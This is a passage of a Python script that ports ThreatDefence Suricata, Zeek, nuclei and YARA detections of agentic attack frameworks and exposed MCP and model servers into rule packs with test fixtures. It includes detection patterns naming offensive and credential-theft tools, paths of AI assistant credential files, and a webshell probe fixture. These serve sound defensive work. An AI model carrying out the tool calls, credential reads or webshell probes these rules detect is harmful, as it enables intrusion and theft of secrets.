    ips = ip_list([l.strip() for l in (td / lst).read_text(encoding="utf-8").splitlines() if l.strip() and not l.startswith("#")], lst)
    by24 = {}
    for v in ips:
        by24.setdefault(".".join(v.split(".")[:3]), []).append(v)
    full = sorted(k + ".0/24" for k, vs in by24.items() if len(set(vs)) == 256)
    single = sorted(v for k, vs in by24.items() if len(set(vs)) != 256 for v in vs)
    consumed |= {lst, "feeds/suricata/agentic-datasets.rules"}
    suri = {"product": "suricata", "category": "network"}
    for rid, vals in (("TD_DS_IPV4", single), ("TD_DS_IPV4_CIDR", full)):
        if not vals:
            sys.exit(f"{rid}: no values")
        first = str(next(iter(ipaddress.ip_network(vals[0]).hosts()), ipaddress.ip_network(vals[0]).network_address))
        flow = {"event_type": "flow", "proto": "TCP", "flow": {"pkts_toserver": 3}}
        add(dict(id=rid, title=f"Reported agentic framework address from the ThreatDefence IPv4 dataset ({len(vals)} entr{'y' if len(vals) == 1 else 'ies'})",
                 sev="HIGH", attack="T1071.001", ls=suri,
                 sels={"dataset": [[c("src_ip", ["cidr", "expand"], *HOME), c("dest_ip", ["cidr"], *vals)],
                                   [c("src_ip", ["cidr"], *vals), c("dest_ip", ["cidr", "expand"], *HOME)]]},
                 cond="dataset",
                 pos=[edoc("p", **flow, src_ip="10.0.0.5", dest_ip=first)], neg=[edoc("n", **flow, src_ip="10.0.0.5", dest_ip="203.0.113.10")]),
            [lst, "feeds/suricata/agentic-datasets.rules:18-19"],
            "Port of the ThreatDefence dataset rules sids 3801070/3801071 (ip.dst/ip.src dataset:isset over td-ipv4.lst, flow:to_server): an inside client talking to a listed address, or a listed address opening a connection to an inside host. Upstream rates both sids confidence Medium (classtype trojan-activity, priority 1).",
            "Reported addresses can be reassigned. Check the traffic and the report in iocs/indicators.csv.")

    # JA-ARTEX-DOC: the JA4 of ARTEX's recording proxy legs (frameworks/artex/source-code-signals.md:21).
    md = "frameworks/artex/source-code-signals.md"
    ja = sorted(set(re.findall(r"\bt1[23]d[0-9a-z]{6}_[0-9a-f]{12}_[0-9a-f]{12}\b", (td / md).read_text(encoding="utf-8").splitlines()[20])))
    if len(ja) != 3:
        sys.exit(f"{md}:21: expected 3 JA4 values, found {ja}")
    consumed.add(md)
    add(dict(id="TD_JA4_ARTEX_DOC", title="TLS client JA4 of ARTEX's recording proxy (go-mitmproxy) upstream legs", sev="LOW", attack="T1090",
             ls=suri, sels={"ja4": [[c("tls.ja4", ["cased"], *ja)]]}, cond="ja4",
             pos=[edoc("p", event_type="tls", tls={"sni": "example.test", "ja4": ja[0]})],
             neg=[edoc("n", event_type="tls", tls={"sni": "example.test", "ja4": ja[0][:-1] + "0"})]),
        [md + ":21"], "The three JA4 values upstream recorded for ARTEX's proxy legs (WebFetch, curl and Python through go-mitmproxy).",
        "Go's crypto/tls gives every Go client the same third JA4 part, and these values are any Go client with the same cipher list and ALPN: a lead, never proof alone.", conf="low")

    # Passive counterpart of EXP-artex-proxy-pool: the header the ARTEX proxy pool answers with.
    pool = "exposure/artex-proxy-pool.csv"
    heads = sorted({r["header"].split(":", 1)[0].strip() for r in csv.DictReader(io.StringIO((td / pool).read_text(encoding="utf-8")))})
    if heads != ["X-Artex-Proxy"]:
        sys.exit(f"{pool}: header names {heads}")
    consumed.add(pool)
    add(dict(id="TD_EXP_ARTEX_PROXY_HEADER", title="Response carries the X-Artex-Proxy header of the ARTEX proxy pool", sev="HIGH", attack="T1090",
             ls=suri, sels={"header": [[c("http.response_header", ["re"], r"(?im)^x-artex-proxy:")]]}, cond="header",
             pos=[edoc("p", resp_headers(("X-Artex-Proxy", "artex-0.4.6")))], neg=[edoc("n", resp_headers(("X-Artex-Proxied", "artex-0.4.6")))]),
        [pool], "Passive counterpart of the upstream exposure list: a server answering with X-Artex-Proxy is an ARTEX proxy node.",
        "Seen only where the response headers are logged (EVE dump-all-headers, pcap).")

    # JA-LAB: the lab's JA4 table as enrichment data, not a rule.
    fp = "lab/tls-fingerprints/fingerprints.csv"
    keep = ("ja4", "stack", "client", "client_versions", "runtime", "tls_library", "alpn", "user_agent")
    labels = []
    for r in csv.DictReader(io.StringIO((td / fp).read_text(encoding="utf-8"))):
        if not re.fullmatch(r"t1[23][di][0-9]{4}[0-9a-z]{2}_[0-9a-f]{12}_[0-9a-f]{12}", r["ja4"]):
            sys.exit(f"{fp}: JA4 {r['ja4']!r}")
        labels.append({k: text_values([r[k]], fp)[0] if r[k] else "" for k in keep})
    labels.sort(key=lambda x: (x["ja4"], x["stack"], x["client"], x["client_versions"]))
    consumed.add(fp)
    ja4_doc = {"source": f"{REPO_URL}/blob/{td_commit}/{fp}", "blob": blobs[fp], "license": "MIT",
               "note": "JA4 (TLS client) labels of HTTP client libraries recorded in the upstream lab. Reference data: one fingerprint is shared by every client of the same library build, so a label names a library, never a tool.",
               "labels": labels}
    uses.update({f: uses.get(f, []) + ["TD_ZEEK_META_NOTICE"] for f in nfiles})
    rules.sort(key=lambda r: r["id"])
    for rel in context:
        uses.setdefault(rel, [])
    return rules, fixtures, ja4_doc, {f: sorted(set(ids)) for f, ids in uses.items()}, context


# ---------------------------------------------------------------- body ports (PR 4d-3)
# Hand ports of the upstream Zeek body and segment checks, and the body and
# header matchers of the upstream nuclei templates as their passive
# counterparts: fields rules over pcap HTTP transactions, where a request
# and its response are one record (the pairing Zeek keeps per connection).
# Each Zeek port names the lines it follows and an anchor that must still be
# in that file. Fixtures are pcap streams in PORT_FIXTURES, checked here by
# the Python mirror and in Go by TestNetworkPackPcapFixtures.
PORT_FIXTURES = "testdata/upstream/threatdefence/network/ports-pcap.jsonl"
PCAP_LS = {"product": "pcap", "category": "network"}
ZBEH = "behaviors/zeek/agentic-behaviors/ai-stack-probes.zeek"
WSP = r"[ \t\r\n]*"
CREDS = r"(?i)\r\n(?:authorization|api-key|x-api-key)\r\n"  # credential_headers, ai-stack-probes.zeek:49
TOOL_HEAD, TOOL_TAIL = r"\x22([^\x22]*[^A-Za-z\x22])?(?i:", r")([^a-z\x22][^\x22]*)?\x22"
SCANNERS = "nmap|masscan|rustscan|nuclei|nikto|gobuster|ffuf|feroxbuster|dirsearch|wpscan"
EXPLOITS = "sqlmap|metasploit|msfvenom|msfconsole|hydra|hashcat|netexec|crackmapexec|enum4linux|impacket|kerbrute|certipy|mimikatz|bloodhound"


def safe_literal(v, where):
    """An upstream literal or pattern a rule ships: at most 2048 characters,
    no control characters, and non-ASCII only as printable text (no bidi
    overrides or zero-width characters)."""
    if len(v) > 2048 or re.search(r"[\x00-\x1f\x7f]", v) or any(ord(ch) >= 0x80 and not graphic(ch) for ch in v):
        sys.exit(f"{where}: value {v[:40]!r} is long or not printable")
    return v


def stream(req_body="", resp_body="", uri="/", method="GET", status="200", req_h=(), resp_h=(), src="203.0.113.10:50000", dst="10.0.0.5:80"):
    """One HTTP transaction as a pcap stream (pcapStream in Go)."""
    req = http_msg(f"{method} {uri} HTTP/1.1", [("Host", "h.test")] + list(req_h), req_body)
    resp = http_msg(f"HTTP/1.1 {status} X", list(resp_h), resp_body)
    return {"src": src, "dst": dst, "client": req, "server": resp}


def tcp_stream(client, first, src="10.0.0.5:50000", dst="203.0.113.10:4444"):
    return {"src": src, "dst": dst, "client": client, "server": "", "client_first": first}


def zeek_body_ports():
    """The ledger's Zeek body, pairing and segment units (PR 4d-3)."""
    outside = {"inside": [[c("src_ip", ["cidr", "expand"], "%home_net%")]]}
    ok = c("http.status", ["num"], "200")
    file_uri = r"^/\.(claude/(\.credentials|settings(\.local)?|mcp)|config/claude/\.credentials|cursor/mcp(_config)?|vscode/mcp|mcp(/config)?)\.json(\?.*)?\z"
    init = [c("http.http_request_body", ["re"], r"\x22jsonrpc\x22"), c("http.http_request_body", ["re"], r"\x22method\x22" + WSP + ":" + WSP + r"\x22initialize\x22"),
            c("http.http_request_body", ["re"], r"\x22protocolVersion\x22")]
    mcp_init = '{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18"}}'
    tools = '{"tools":[{"name":"nmap_scan","inputSchema":{}},{"name":"sqlmap","inputSchema":{}}]}'
    call = '{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"sqlmap_scan","arguments":{}}}'
    return [
        dict(id="TD_ZEEK_B_AIFILE_SERVED", title="AI assistant credential or MCP configuration file served to an outside address",
             ref=ZBEH + ":41-44,86-96,146-154", anchor="claudeAiOauth|mcpServers|servers", sev="HIGH", attack="T1552.001",
             sels={"served": [[c("http.uri", ["re"], file_uri), ok,
                               c("http.http_response_body", ["re"], r"\x22(claudeAiOauth|mcpServers|servers)\x22" + WSP + ":" + WSP + r"\{")]], **outside},
             cond="served and not inside",
             pos=[stream(uri="/.vscode/mcp.json", resp_body='{"servers": {"x": {}}}')],
             neg=[stream(uri="/.vscode/mcp.json", resp_body='{"servers": {"x": {}}}', status="404")]),
        dict(id="TD_ZEEK_B_MCP_OPEN", title="MCP server answered an initialize from outside that sent no credentials",
             ref=ZBEH + ":49-51,106-126,155-161", anchor="MCP_Server_Open_To_Outside", sev="MEDIUM", attack="T1595.002",
             sels={"open": [init + [ok, c("http.http_response_body", ["re"], r"\x22serverInfo\x22")]],
                   "creds": [[c("http.header_names", ["re"], CREDS)]], **outside},
             cond="open and not creds and not inside",
             pos=[stream(method="POST", uri="/mcp", req_body=mcp_init, resp_body='{"result":{"serverInfo":{"name":"x"}}}')],
             neg=[stream(method="POST", uri="/mcp", req_body=mcp_init, resp_body='{"result":{"serverInfo":{"name":"x"}}}', req_h=[("Authorization", "Bearer t")])]),
        dict(id="TD_ZEEK_B_MODEL_OPEN", title="Model server gave its model list to an outside client that sent no API key",
             ref=ZBEH + ":46-49,97-101,162-170", anchor="Model_Server_Open_To_Outside", sev="MEDIUM", attack="T1595.002",
             sels={"get": [[c("http.http_method", ["cased"], "GET"), ok]],
                   "tags": [[c("http.uri", ["re"], r"^/api/tags/?(\?.*)?\z"), c("http.http_response_body", ["re"], r"\x22models\x22"),
                             c("http.http_response_body", ["re"], r"\x22digest\x22")]],
                   "models": [[c("http.uri", ["re"], r"^/v1/models/?(\?.*)?\z"), c("http.http_response_body", ["re"], r"\x22object\x22" + WSP + ":" + WSP + r"\x22list\x22"),
                               c("http.http_response_body", ["re"], r"\x22data\x22")]],
                   "creds": [[c("http.header_names", ["re"], CREDS)]], **outside},
             cond="get and (tags or (models and not creds)) and not inside",
             pos=[stream(uri="/api/tags", resp_body='{"models":[{"name":"m","digest":"d"}]}'),
                  stream(uri="/v1/models", resp_body='{"object":"list","data":[]}')],
             neg=[stream(uri="/v1/models", resp_body='{"object":"list","data":[]}', req_h=[("X-API-Key", "k")])]),
        dict(id="TD_ZEEK_B_MCP_LISTED", title="MCP server listed a scanner and an exploitation or credential tool",
             ref=ZBEH + ":54-57,62-63,133-144", anchor="MCP_Attack_Tools_Listed", sev="HIGH", attack="T1071.001",
             sels={"listed": [[c("http.http_response_body", ["re"], r"\x22inputSchema\x22"),
                               c("http.http_response_body", ["re"], r"\x22name\x22" + WSP + ":" + WSP + TOOL_HEAD + SCANNERS + TOOL_TAIL),
                               c("http.http_response_body", ["re"], r"\x22name\x22" + WSP + ":" + WSP + TOOL_HEAD + EXPLOITS + TOOL_TAIL)]]},
             cond="listed", pos=[stream(method="POST", uri="/mcp", resp_body=tools)],
             neg=[stream(method="POST", uri="/mcp", resp_body=tools.replace("sqlmap", "sqlmapper"))]),
        dict(id="TD_ZEEK_B_MCP_CALLED", title="MCP client called an attack tool with tools/call",
             ref=ZBEH + ":52,58-61,121-129", anchor="MCP_Attack_Tool_Called", sev="HIGH", attack="T1059",
             sels={"called": [[c("http.http_request_body", ["re"], r"\x22jsonrpc\x22"),
                               c("http.http_request_body", ["re"], r"\x22method\x22" + WSP + ":" + WSP + r"\x22tools/call\x22"),
                               c("http.http_request_body", ["re"], r"\x22params\x22" + WSP + ":" + WSP + r"\{(" + WSP + r"\x22_meta\x22" + WSP + ":" + WSP
                                        + r"\{[^{}]*\}" + WSP + ",)?" + WSP + r"\x22name\x22" + WSP + ":" + WSP + TOOL_HEAD + "nuclei|nikto|gobuster|ffuf|feroxbuster|dirsearch|wpscan|" + EXPLOITS + TOOL_TAIL)]]},
             cond="called", pos=[stream(method="POST", uri="/mcp", req_body=call)],
             neg=[stream(method="POST", uri="/mcp", req_body=call.replace("sqlmap_scan", "hydrate_cache"))]),
        dict(id="TD_ZEEK_ARTEX_CONSOLE", title="ARTEX console page (title, renamed-build title ending or console text) served",
             ref="frameworks/artex/zeek/artex/main.zeek:64-81,143-150", anchor="const console_titles: pattern", sev="HIGH", attack="T1071.001",
             sels={"page": [[c("http.http_response_body", ["re"], r"<title>(ARTEX|ScopeWeaver|LUCK)[ :\-<]|(?i:Autonomous Penetration Testing Console)</title>"
                                      "|自主渗透测试控制台</title>|자율 침투 테스트 콘솔</title>|LLM 驱动的自主渗透测试系统控制台|自律型ペネトレーションテストコンソール"
                                      r"|content=\x22Authorized operations console\x22")]]},
             cond="page", pos=[stream(resp_body="<html><title>Kestrel — 自主渗透测试控制台</title>")],
             neg=[stream(resp_body="<html><title>Kestrel — 自主渗透测试控制台 </title>")]),
        dict(id="TD_ZEEK_AUTOCVE_BODY", title="AutoCVE API welcome or console page served",
             ref="frameworks/autocve/zeek/autocve/main.zeek:24-30,43-52", anchor="/Welcome to AutoCVE API/", sev="MEDIUM", attack="T1071.001",
             sels={"api": [[c("http.http_response_body", ["contains", "cased"], "Welcome to AutoCVE API"), c("http.http_response_body", ["contains", "cased"], "demo_account")]],
                   "page": [[c("http.http_response_body", ["contains", "cased"], "<title>AutoCVE</title>")]]},
             cond="api or page", pos=[stream(resp_body='{"message":"Welcome to AutoCVE API","demo_account":"x"}')],
             neg=[stream(resp_body='{"message":"Welcome to AutoCVE API"}')]),
        dict(id="TD_ZEEK_CAIRN_BODY", title="Cairn console page or Cairn server data served",
             ref="frameworks/cairn/zeek/cairn/main.zeek:24-41,58-79", anchor="/reasonBeaconPulse/", sev="HIGH", attack="T1071.001",
             sels={"beacon": [[c("http.http_response_body", ["contains", "cased"], "reasonBeaconPulse"), c("http.http_response_body", ["contains", "cased"], "cytoscape")]],
                   "title": [[c("http.http_response_body", ["contains", "cased"], "<title>衍迹")]],
                   "scripts": [[c("http.server", ["contains", "cased"], "uvicorn"), c("http.http_response_body", ["contains", "cased"], "/static/vendor/cytoscape-elk.js"),
                                c("http.http_response_body", ["contains", "cased"], "/static/vendor/alpine.min.js")]],
                   "api": [[c("http.http_response_body", ["contains", "cased"], "Fact-graph based collaborative exploration protocol")],
                           [c("http.http_response_body", ["contains", "cased"], '"unclaimed_intent_count"'), c("http.http_response_body", ["contains", "cased"], '"working_intent_count"')]]},
             cond="beacon or title or scripts or api",
             pos=[stream(resp_body='<script src="/static/vendor/cytoscape-elk.js"></script><script src="/static/vendor/alpine.min.js"></script>', resp_h=[("Server", "uvicorn")])],
             neg=[stream(resp_body='<script src="/static/vendor/cytoscape-elk.js"></script><script src="/static/vendor/alpine.min.js"></script>', resp_h=[("Server", "nginx")])]),
        dict(id="TD_ZEEK_HERMES_BODY", title="Hermes Agent dashboard or sign-in page served",
             ref="frameworks/hermes/zeek/hermes/main.zeek:24-27,54-57", anchor="Hermes Agent - Dashboard", sev="MEDIUM", attack="T1071.001",
             sels={"page": [[c("http.http_response_body", ["contains", "cased"], "<title>Hermes Agent - Dashboard</title>")],
                            [c("http.http_response_body", ["contains", "cased"], "— Hermes Agent</title>")]]},
             cond="page", pos=[stream(resp_body="<title>Sign in — Hermes Agent</title>")], neg=[stream(resp_body="<title>Sign in - Hermes Agent</title>")]),
        dict(id="TD_ZEEK_CSAI_OSPROBE_BODY", title="CyberStrikeAI webshell OS probe sent or answered",
             ref="frameworks/cyberstrikeai/zeek/cyberstrikeai/main.zeek:49-51,110-120", anchor="const os_probe_answer: pattern = /:OSPROBE_Windows_NT:END/",
             sev="HIGH", attack="T1505.003",
             sels={"probe": [[c("http.http_request_body", ["contains", "cased"], "OSPROBE_")],
                             [c("http.http_response_body", ["contains", "cased"], ":OSPROBE_Windows_NT:END")]]},
             cond="probe", pos=[stream(method="POST", uri="/shell.php", req_body="cmd=echo OSPROBE_$(uname)")],
             neg=[stream(method="POST", uri="/shell.php", req_body="cmd=echo OSPROBE$(uname)")]),
        dict(id="TD_ZEEK_CSAI_TCPIMPLANT", title="CyberStrikeAI TCP implant greeting (a first segment of exactly CSB1)",
             ref="frameworks/cyberstrikeai/zeek/cyberstrikeai/tcp-implant.sig:1-8", anchor="payload-size == 4", sev="HIGH", attack="T1095",
             sels={"magic": [[c("tcp.first_segment_len", ["num"], "4"), c("tcp.payload", ["startswith", "cased"], "CSB1")]]},
             cond="magic", pos=[tcp_stream("CSB1" + "\x00\x00\x00\x10{}", 4)], neg=[tcp_stream("CSB1" + "\x00\x00\x00\x10{}", 5)]),
        dict(id="TD_ZEEK_HEX_BODY", title="HexStrike AI tools API server health answer served",
             ref="frameworks/hexstrike/zeek/hexstrike/main.zeek:46-47,89-93", anchor="/HexStrike AI Tools API Server is operational/", sev="HIGH", attack="T1071.001",
             sels={"health": [[c("http.http_response_body", ["contains", "cased"], "HexStrike AI Tools API Server is operational")]]},
             cond="health", pos=[stream(uri="/health", resp_body='{"message":"HexStrike AI Tools API Server is operational"}')],
             neg=[stream(uri="/health", resp_body='{"message":"HexStrike AI Tools API Server is not operational"}')]),
        dict(id="TD_ZEEK_LUAN_BODY", title="LuaN1aoAgent workbench page served",
             ref="frameworks/luan1aoagent/zeek/luan1aoagent/main.zeek:34-35,71-75", anchor="const console_title: pattern", sev="HIGH", attack="T1071.001",
             sels={"page": [[c("http.http_response_body", ["contains", "cased"], "<title>鸾鸟渗透智能体")]]},
             cond="page", pos=[stream(resp_body="<title>鸾鸟渗透智能体 · Agent Workbench</title>")], neg=[stream(resp_body="<title>鸾鸟渗透 · Agent Workbench</title>")]),
    ]


def sel_holds(sel, raw):
    return any(all(cond_holds(c, raw) for c in group) for group in sel)


def cond_eval(cond, sels, raw):
    """Python mirror of a condition built from selection names, and, or, not and parentheses."""
    expr = re.sub(r"[A-Za-z_][A-Za-z0-9_]*", lambda m: m.group(0) if m.group(0) in ("and", "or", "not") else str(sel_holds(sels[m.group(0)], raw)), cond)
    if not re.fullmatch(r"(True|False|and|or|not|[ ()])*", expr):
        sys.exit(f"condition {cond!r}")
    return eval(expr, {"__builtins__": {}})  # only True, False, and, or, not and parentheses remain


def nuclei_sels(path, td):
    """The response matchers of one upstream nuclei template as selections
    over a pcap HTTP transaction (word, regex, and the dsl forms used)."""
    doc = yaml.safe_load((td / path).read_text(encoding="utf-8"))
    (req,) = doc["http"]
    if req.get("matchers-condition") not in (None, "or"):
        sys.exit(f"{path}: matchers-condition {req.get('matchers-condition')}")
    part_field = {"body": "http.http_response_body", "header": "http.response_header"}
    sels = {}
    for n, m in enumerate(req["matchers"]):
        group = []
        if m["type"] in ("word", "regex"):
            if m.get("condition", "or") != "and" and len(m.get("words", m.get("regex", []))) != 1:
                sys.exit(f"{path}: matcher {m.get('name')} with condition or")
            for v in m.get("words", []):
                group.append(c(part_field[m["part"]], ["contains"] + ([] if m.get("case-insensitive") else ["cased"]), sigma_lit(v)))
            for v in m.get("regex", []):
                group.append(c(part_field[m["part"]], ["re"], v))
        elif m["type"] == "dsl" and len(m["dsl"]) == 1:
            for term in m["dsl"][0].split(" && "):
                if t := re.fullmatch(r"status_code == (\d{3})", term):
                    group.append(c("http.status", ["num"], t.group(1)))
                elif t := re.fullmatch(r'contains\(body, "([^"\\]+)"\)', term):
                    group.append(c("http.http_response_body", ["contains", "cased"], sigma_lit(t.group(1))))
                elif t := re.fullmatch(r'regex\("((?:[^"\\]|\\.)+)", (body|header)\)', term):
                    group.append(c(part_field[t.group(2)], ["re"], t.group(1).replace('\\"', '"')))
                else:
                    sys.exit(f"{path}: dsl term {term!r}")
        else:
            sys.exit(f"{path}: matcher type {m['type']}")
        for cd in group:
            if "re" in cd["mods"]:
                re.compile(cd["values"][0])
            safe_literal(cd["values"][0], path)
        sels[re.sub(r"[^a-z0-9]+", "_", m.get("name", f"m{n}").lower())] = [group]
    return sels


def exp_ports(td, tracked):
    """The passive counterparts of the upstream exposure scans: one rule per
    nuclei template, its response matchers over pcap."""
    out = []
    for path in sorted(p for p in tracked if p.startswith("exposure/nuclei/") and p.endswith(".yaml")):
        sels = nuclei_sels(path, td)
        stem = re.sub(r"[^A-Z0-9]+", "_", path.rsplit("/", 1)[1][:-5].upper())
        name = yaml.safe_load((td / path).read_text(encoding="utf-8"))["info"]["name"]
        pos, first = [], None
        for sname, (group,) in sels.items():  # one positive per matcher; the negative changes one character of the first one
            fv = {"http.status": "200"}
            for cd in group:
                f = cd["field"]
                v = gen_string(sre_parse.parse(cond_pattern(cd), re.A), 0)
                if f == "http.status":
                    fv[f] = cd["values"][0]
                elif f == "http.response_header":
                    v = v.lstrip("\r\n")
                    fv[f] = fv.get(f, "") + (v.replace(":", ": ", 1) if ":" in v else "X-Fixture: " + v) + "x\r\n"
                else:
                    fv[f] = fv.get(f, "") + v + " "
                if f != "http.status":
                    first = first or v
            fx = pcap_fixture("http", dict(fv, src_ip="203.0.113.10", src_port="50000", dest_ip="10.0.0.5", dest_port="80"), "")
            pos.append({k: v for k, v in fx.items() if k != "fixture"})
        cond = " or ".join(sels)
        neg = next(([dict(pos[0], server=pos[0]["server"].replace(first, alt))] for i in range(len(first)) for rep in "#Q"
                    for alt in [first[:i] + rep + first[i + 1:]] if not cond_eval(cond, sels, pcap_raw(dict(pos[0], server=pos[0]["server"].replace(first, alt))))), None)
        if neg is None:
            sys.exit(f"{path}: no negative fixture")
        out.append(dict(id=f"TD_EXP_{stem}", title=f"Passive match of the upstream exposure check: {name}", ref=path, sev="MEDIUM", attack="T1071.001",
                        sels=sels, cond=cond, pos=pos, neg=neg))
    return out


def convert_bodies(td, tracked, blobs, td_commit, valid_attack):
    """Zeek body ports and nuclei passive counterparts: rules, fixtures, {file: rule ids}."""
    rules, fixtures, uses = [], [], {}
    ports = [(p, True) for p in zeek_body_ports()] + [(p, False) for p in exp_ports(td, tracked)]
    for p, zeek in ports:
        path = p["ref"].split(":")[0]
        if path not in blobs or (zeek and p["anchor"] not in (td / path).read_text(encoding="utf-8")):
            sys.exit(f"{p['id']}: {p['ref']} no longer holds {p.get('anchor')!r}; re-port it")
        uses.setdefault(path, []).append(p["id"])
        desc = (f"Port of the ThreatDefence Zeek script {p['ref']} as a fields rule over pcap records (hand-ported data, not run)." if zeek else
                f"Passive counterpart of the ThreatDefence exposure scan {path}: its response matchers over pcap HTTP transactions (read as data; nuclei is not run).")
        r = {"id": p["id"], "title": p["title"], "description": desc + " A request and its response are one pcap record.",
             "severity": p["sev"], "confidence": "medium",
             "false_positive_notes": "Seen only in cleartext HTTP in pcap: EVE and Zeek logs carry no bodies. Zeek's local networks are --home-net (default RFC 1918).",
             "mitre_attack": p["attack"] if p["attack"] in valid_attack else "",
             "references": [f"{REPO_URL}/blob/{td_commit}/{path}", f"git-blob:{blobs[path]}", f"upstream:{p['ref']}"],
             "match": {"type": "fields", "logsource": PCAP_LS, "selections": p["sels"], "condition": p["cond"]}}
        for sel in p["sels"].values():
            for cd in (cd for group in sel for cd in group):
                for v in cd["values"]:
                    safe_literal(v, p["id"])
        rules.append(r)
        for kind, streams in (("match", p["pos"]), ("nomatch", p["neg"])):
            for n, s in enumerate(streams):
                s = dict(s, fixture=f"{p['id']}:{kind}")
                if cond_eval(p["cond"], p["sels"], pcap_raw(s)) != (kind == "match"):
                    sys.exit(f"{p['id']}: {kind} fixture {n} does not hold in the Python mirror")
                fixtures.append(s)
    rules.sort(key=lambda r: r["id"])
    return rules, fixtures, {f: sorted(ids) for f, ids in uses.items()}


def convert_yara(td, commit, commit_date, blobs, valid_attack, taken, copyright_line):
    """(pack, {vendored path: bytes}, {upstream path: [rule ids]})."""
    rules, vendored, ids_by_file = [], {}, {}
    for p in yara_files(td):
        rel = p.relative_to(td).as_posix()
        data = p.read_bytes()
        dst = f"{YARA_DIR}/{p.name}"
        if dst in vendored:
            sys.exit(f"{rel}: vendored name {p.name} is not unique")
        vendored[dst] = data
        ids_by_file[rel] = []
        for name, meta in yara_rules(rel, data.decode("utf-8")):
            r = yara_rule_json(name, meta, rel, commit, blobs, valid_attack)
            rules.append(r)
            ids_by_file[rel].append(r["id"])
    ids = [r["id"] for r in rules]
    dup = sorted({i for i in ids if ids.count(i) > 1} | (set(ids) & taken))
    if dup:
        sys.exit(f"YARA rule ID collision: {dup}")
    rules.sort(key=lambda r: r["id"])
    pack = {
        "pack": YARA_PACK, "version": f"{commit_date}-{commit[:7]}",
        "attribution": {"name": "ThreatDefence agentic-attack-detections", "repository": REPO_URL, "commit": commit,
                        "snapshot_date": commit_date, "license": "MIT", "copyright": copyright_line,
                        "notice": "Rules generated from ThreatDefence YARA rule names and meta under the MIT License; the .yar sources are vendored in rules/upstream/yara/. See THIRD_PARTY_NOTICES."},
        "rules": rules,
    }
    return pack, vendored, ids_by_file


def convert_suricata(td, tracked, blobs, td_commit, valid_attack, version, attribution):
    """Vendored files, the network pack, native fixtures, inventory items and counts."""
    files = sorted(p for p in tracked if SURI_GLOB.match(p))
    vendored, rules, natives, fixtures, items, sids, noalert = {}, [], [], [], {}, set(), 0
    unsupported, superset, pcre_seen, setters = {}, [], set(), {}
    for rel in files:  # the signatures that set each flow bit
        for line in (td / rel).read_text(encoding="utf-8").splitlines():
            if line.strip() and not line.strip().startswith("#"):
                head, o = suri_options(line.strip())
                for k, v in o:
                    if k == "flowbits" and v.startswith("set,"):
                        setters.setdefault(v[4:], []).append((head, o, dict(o)["sid"]))
    for rel in files:
        data = (td / rel).read_bytes()
        vendored[SURI_DIR + rel] = data
        file_rules, file_noalert, file_native, file_unsup = [], 0, [], {}
        for n, line in enumerate(data.decode("utf-8").splitlines(), 1):
            s = line.strip()
            if not s or s.startswith("#"):
                continue
            try:
                head, o = suri_options(s)
                if head[0] != "alert":
                    raise ValueError(f"action {head[0]!r}")
                sid, r = suri_rule(o, rel, td_commit, blobs[rel], valid_attack)
            except (ValueError, IndexError) as e:
                sys.exit(f"{rel}:{n}: {e}")
            if sid in sids:
                sys.exit(f"{rel}:{n}: sid {sid} repeated")
            sids.add(sid)
            for k, v in o:  # every PCRE-only pattern, alerting or not, must be in PCRE_ONLY
                pat = re.fullmatch(r'!?"/(.*)/[A-Za-z]*"', v, re.S) if k == "pcre" else None
                if pat and pcre_only(pat.group(1)):
                    if pat.group(1) not in [orig for orig, _, _ in PCRE_ONLY.get(sid, [])]:
                        sys.exit(f"{rel}:{n}: sid {sid}: PCRE-only construct not in PCRE_ONLY")
                    pcre_seen.add(sid)
            if r is None:
                file_noalert += 1
                continue
            file_rules.append(r["id"])
            rules.append(r)
            try:
                nr, sup = native_rule(head, o, sid, r, setters)
                pos, neg = native_fixtures(nr, head[1])
            except Unsupported as e:
                file_unsup[sid] = unsupported[sid] = str(e)
                continue
            except ValueError as e:
                sys.exit(f"{rel}:{n}: {e}")
            natives.append(nr)
            file_native.append(nr["id"])
            fixtures += [pos, neg]
            if sup:
                superset.append(sid)
        noalert += file_noalert
        reason = f"vendored to {SURI_DIR}{rel}; each alerting sid names an imported Suricata EVE alert (TD_SURI_<sid>), which needs Suricata running this file"
        if file_native:
            reason += f"; {len(file_native)} sid(s) also run natively over EVE and pcap records (TD_SURI_<sid>_NATIVE)"
        if file_noalert:
            reason += f"; {file_noalert} noalert sid(s) only set a flow bit and get no rule"
        items[rel] = {"path": rel, "blob": blobs[rel], "class": classify(rel)[0], "kind": "suricata",
                      "disposition": "partial", "reason": reason, "rule_ids": sorted(file_rules + file_native)}
        if file_unsup:
            items[rel]["native_unsupported"] = dict(sorted(file_unsup.items(), key=lambda kv: int(kv[0])))
    if pcre_seen != set(PCRE_ONLY):
        sys.exit(f"PCRE_ONLY entries no upstream rule uses: {sorted(set(PCRE_ONLY) - pcre_seen)}")
    sid_of = lambda r: int(r["id"].split("_")[2])
    rules = sorted(rules + natives, key=lambda r: (sid_of(r), r["id"]))
    pack = {"pack": SURI_PACK, "version": version,
            "attribution": dict(attribution, notice="Rules from ThreatDefence content under the MIT License: Suricata signatures (vendored unchanged in rules/upstream/suricata/) as imported-alert and native rules, ports of the Zeek scripts, Zeek intel rows, the Suricata IPv4 dataset, JA4 values and the ARTEX proxy header. See THIRD_PARTY_NOTICES."),
            "rules": rules}
    by_kw = {}
    for why in unsupported.values():
        by_kw[why] = by_kw.get(why, 0) + 1
    counts = {"files": len(files), "sids": len(sids), "rules": len(rules) - len(natives), "noalert": noalert,
              "native": {"rules": len(natives), "unsupported": len(unsupported), "superset_sids": sorted(superset, key=int),
                         "unsupported_by_reason": dict(sorted(by_kw.items()))}}
    fixture_lines = {f: b"".join(dump_line(e) for e in fixtures if ("client" in e) == (f == NATIVE_PCAP_FIXTURES))
                     for f in (NATIVE_FIXTURES, NATIVE_PCAP_FIXTURES)}
    return pack, vendored, items, counts, fixture_lines


# ---------------------------------------------------------------- SIEM and correlation ports (PR 6c)
# Hand ports of upstream KQL hunts, analytics and Zeek/Suricata/EVE sequences
# to fields rules and correlations in their own pack. Each unit names the
# upstream lines it follows and an anchor that must still be in that file, so
# an upstream edit stops the generator instead of shipping a stale port. Every
# rule of a unit is proved by fixtures (testdata/upstream/threatdefence/siem/)
# that correlate.TestSiemPackFixtures loads through the real adapters and the
# hunt engine: each fixture lists the unit's rules that must fire, and every
# other rule of the unit must stay quiet. Correlations follow the upstream join
# keys; KQL bin() windows become Sigma's sliding windows (a superset).
SIEM_PACK = "threatdefence-siem"
SIEM_FIXTURES = "testdata/upstream/threatdefence/siem/siem.jsonl"
